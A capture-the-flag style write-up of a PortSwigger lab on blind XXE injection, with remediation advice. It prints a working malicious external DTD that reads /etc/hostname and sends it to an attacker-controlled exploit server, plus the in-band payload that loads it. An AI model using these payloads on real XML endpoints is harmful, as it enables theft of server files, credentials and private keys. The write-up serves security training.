# Exploiting Blind XXE to Exfiltrate Data Using a Malicious External DTD

- **Lab:** Exploiting blind XXE to exfiltrate data using a malicious external DTD
- **Platform:** PortSwigger Web Security Academy
- **Category:** XML External Entity Injection (OWASP A05:2021, Security Misconfiguration; CWE-611), blind, out-of-band exfiltration via a malicious external DTD
- **Difficulty:** Practitioner
- **Tool:** Burp Suite Community (Repeater), PortSwigger exploit server
- **URL:** https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-exfiltration

## Environment & Scope

Isolated training lab on PortSwigger's Web Security Academy. Each lab runs on a dedicated, disposable instance tied to my own account, and the exploit server is the lab's own attacker-controlled host. No third-party or production systems were involved.

## Objective

The "Check stock" feature parses XML but does not return the result, so this is a blind XXE: there is no in-band channel to read a file back. The technique is out-of-band exfiltration. I host a malicious external DTD on a server I control (the lab's exploit server), define XML parameter entities in it that read a local file and embed its contents into a URL pointing back at my server, then invoke that external DTD from the in-band XXE payload. The file travels to my exploit server's access log. The target is `/etc/hostname`, chosen because it is a single line: a file with newlines would break the exfiltration URL. The goal is to exfiltrate the server's hostname.

## Reconnaissance

The stock check sends XML, but the response does not reflect any injected value, so a classic file-read XXE would have nowhere to show the result. Blind XXE is exploited out-of-band instead: make the parser send the data to infrastructure the attacker controls. This requires XML parameter entities, declared and referenced with `%` rather than `&`, because general entities cannot be used to build the exfiltration construct across DTD boundaries. The exploit server gives both a place to host the malicious DTD and an access log to receive the stolen data.

## Exploitation

### Step 1: Host a malicious external DTD on the exploit server

I stored the following at `/exploit.dtd` on the exploit server:

```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM 'https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/?x=%file;'>">
%eval;
%exfiltrate;
```

`%file` reads `/etc/hostname`. `%eval` declares a further parameter entity, `%exfiltrate`, whose system identifier is a URL to the exploit server with the file contents (`%file;`) appended to the query string. The inner percent is written as `&#x25;` so the nested entity declaration is formed at the right stage of parsing rather than being expanded too early. Invoking `%eval;` and then `%exfiltrate;` triggers the outbound request.

### Step 2: Invoke the external DTD from the in-band payload

In Repeater I set the stock check body to declare a parameter entity pointing at the hosted DTD and immediately invoke it:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/exploit.dtd"> %xxe;]>
<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>
```

### Step 3: Read the exfiltrated data from the access log

The stock check response carried nothing useful, as expected for a blind endpoint, but the exploit server access log recorded the back-end's out-of-band request:

```
10.0.3.131  "GET //?x=f0140b37cfe3 HTTP/1.1"  200  User-Agent: Java/21.0.1
```

The back-end (a Java XML parser) fetched the DTD and then requested the exfiltration URL with the contents of `/etc/hostname` appended, so the hostname is `f0140b37cfe3`. Submitting that value solved the lab. The value is from a disposable lab instance.

## Impact

Blind XXE, where the response reveals nothing, is still fully exploitable for data theft. By hosting an external DTD and using parameter entities, an attacker reads a server-side file and exfiltrates it over an outbound request to infrastructure they control, with no reflected output required. The same channel steals application source, configuration holding credentials, or private keys, limited mainly by what the parser can read and by which characters survive in a URL, which is why newline-free files are targeted. The access log, not the application response, is the output channel.

## Remediation

- **Disable DTD processing and external entity resolution in the XML parser.** With external DTDs and parameter entities forbidden, neither the in-band invocation nor the out-of-band fetch can occur. This is the root-cause fix.
- **Filter outbound network access from the parsing host.** Egress filtering means that even a parser which resolves entities cannot reach attacker infrastructure to deliver the data, as defence in depth.
- **Prefer a format without entity features for simple inputs,** such as JSON, so there is no DTD to abuse.

## Key takeaway

The endpoint was blind, so I exfiltrated out-of-band: a malicious external DTD on my exploit server used parameter entities to read `/etc/hostname` and append it to a URL back to me, invoked from the in-band payload, and the hostname (`f0140b37cfe3`) arrived in my access log. No reflected output is needed to steal data through XXE: disable external entity and DTD processing, and filter outbound traffic from XML parsers.
